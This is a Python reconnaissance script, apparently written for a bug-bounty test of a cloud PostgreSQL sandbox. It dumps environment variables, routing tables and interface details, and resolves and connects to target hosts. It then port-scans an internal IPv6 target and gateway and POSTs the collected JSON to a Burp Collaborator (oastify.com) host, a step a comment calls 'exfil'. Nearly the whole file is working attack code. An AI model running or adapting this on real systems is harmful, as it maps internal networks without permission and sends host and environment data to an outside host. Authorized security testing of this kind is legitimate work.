import os, json, socket, subprocess, hashlib

TGT6 = "fda7:a938:5bfe:5fa6:0:5ff:fe03:7314"
GW6 = "fda7:a938:5bfe:5fa6::1"
TGT4_INT = "10.1.17.177"
TGT_PUB = "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com"

MASK = ("PASS", "SECRET", "TOKEN", "CERT", "CA_", "CREDENTIAL", "ACCESS_KEY", "_KEY")


def mask_env():
    out = {}
    for k, v in sorted(os.environ.items()):
        if "DATABASE_URL" in k.upper() or any(s in k.upper() for s in MASK):
            out[k] = "MASKED(len=%d,sha256=%s)" % (len(v), hashlib.sha256(v.encode()).hexdigest()[:12])
        else:
            out[k] = v[:120]
    return out


def net_snapshot():
    o = {}
    for p in ("/proc/net/route", "/proc/net/ipv6_route", "/proc/net/fib_trie", "/etc/resolv.conf", "/etc/hosts"):
        try:
            o[p] = open(p).read()[:1500]
        except Exception as e:
            o[p] = "ERR:" + str(e)[:60]
    for cmd in (["ip", "addr"], ["ip", "-6", "route"]):
        try:
            o[" ".join(cmd)] = subprocess.run(cmd, capture_output=True, text=True, timeout=5).stdout[:1500]
        except Exception as e:
            o[" ".join(cmd)] = "ERR:" + str(e)[:60]
    return o


def tcp(addr, port, tmo=2.0, fam=socket.AF_INET):
    try:
        s = socket.socket(fam, socket.SOCK_STREAM)
        s.settimeout(tmo)
        s.connect((addr, port))
        peer = str(s.getpeername())
        s.close()
        return "OPEN " + peer
    except Exception as e:
        m = str(e)
        return "REF" if "refused" in m else ("TO" if ("timed" in m or "unreach" in m) else m[:40])


def dns(name):
    try:
        return socket.gethostbyname_ex(name)
    except Exception as e:
        return "NX:" + str(e)[:60]


def scan6(addr, ports, tmo=0.7, workers=300):
    import concurrent.futures as cf
    open_ports = {}
    def one(p):
        try:
            s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            s.settimeout(tmo)
            s.connect((addr, p))
            s.close()
            return p, "OPEN"
        except Exception as e:
            m = str(e)
            if "refused" in m:
                return None
            return p, ("TO" if ("timed" in m or "unreach" in m) else m[:30])
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        for res in ex.map(one, ports, chunksize=64):
            if res:
                open_ports[res[0]] = res[1]
    return open_ports


def scan_summary(addr, workers=64, tmo=1.5):
    import concurrent.futures as cf
    from collections import Counter
    c = Counter()
    opens = []
    def one(p):
        try:
            s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
            s.settimeout(tmo)
            s.connect((addr, p))
            s.close()
            return p, "OPEN"
        except Exception as e:
            m = str(e)
            if "refused" in m:
                return p, "REF"
            if "timed" in m or "unreach" in m:
                return p, "TO"
            return p, m[:30]
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        for p, st in ex.map(one, [22,80,443,5432,12691,12692,20294,20295,8080,8443,9000,18099,9092,6379,27017,11211,9200,5601,3000], chunksize=8):
            c[st] += 1
            if st == "OPEN":
                opens.append(p)
    return {"counts": dict(c), "open": opens}


def run_probe():
    try:
        import urllib.request as _u
        _u.urlopen(_u.Request("http://8foq7vrr9r39scbezzpjlguci3oucwv1v9gdt5jxfm.oastify.com/start", data=b"probe-start", method="POST"), timeout=10)
    except Exception:
        pass
    res = {
        "host": socket.gethostname(),
        "env": mask_env(),
        "net": net_snapshot(),
        "dns": {
            "target.e": dns(TGT_PUB),
            "target.i": dns("falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com"),
            "own_pg.b": dns("pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com"),
        },
        "tcp4": {
            "tgt_pub_12692": tcp(TGT_PUB, 12692),
            "tgt_pub_12691": tcp(TGT_PUB, 12691),
            "tgt_int_12692": tcp(TGT4_INT, 12692),
            "own_pg_pub_20294": tcp("pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com", 20294),
        },
        "tcp6": {
            "tgt_ula_12691": tcp(TGT6, 12691, fam=socket.AF_INET6),
            "tgt_ula_12692": tcp(TGT6, 12692, fam=socket.AF_INET6),
            "gw_22": tcp(GW6, 22, fam=socket.AF_INET6),
            "scan_summary": scan_summary(TGT6),
        },
    }
    txt = json.dumps(res, default=str)
    # exfil via Burp Collaborator (container nao alcanca LAN da VPS)
    try:
        import urllib.request as _u
        _u.urlopen(_u.Request("http://8foq7vrr9r39scbezzpjlguci3oucwv1v9gdt5jxfm.oastify.com/probe", data=txt.encode(), headers={"Content-Type":"application/json"}, method="POST"), timeout=10)
    except Exception as _e:
        print("EXFIL-ERR", str(_e)[:100], flush=True)
    print("PROBE-BEGIN len=%d" % len(txt), flush=True)
    for i in range(0, len(txt), 600):
        print("PROBE[%d] %s" % (i, txt[i:i+600]), flush=True)
    print("PROBE-END", flush=True)
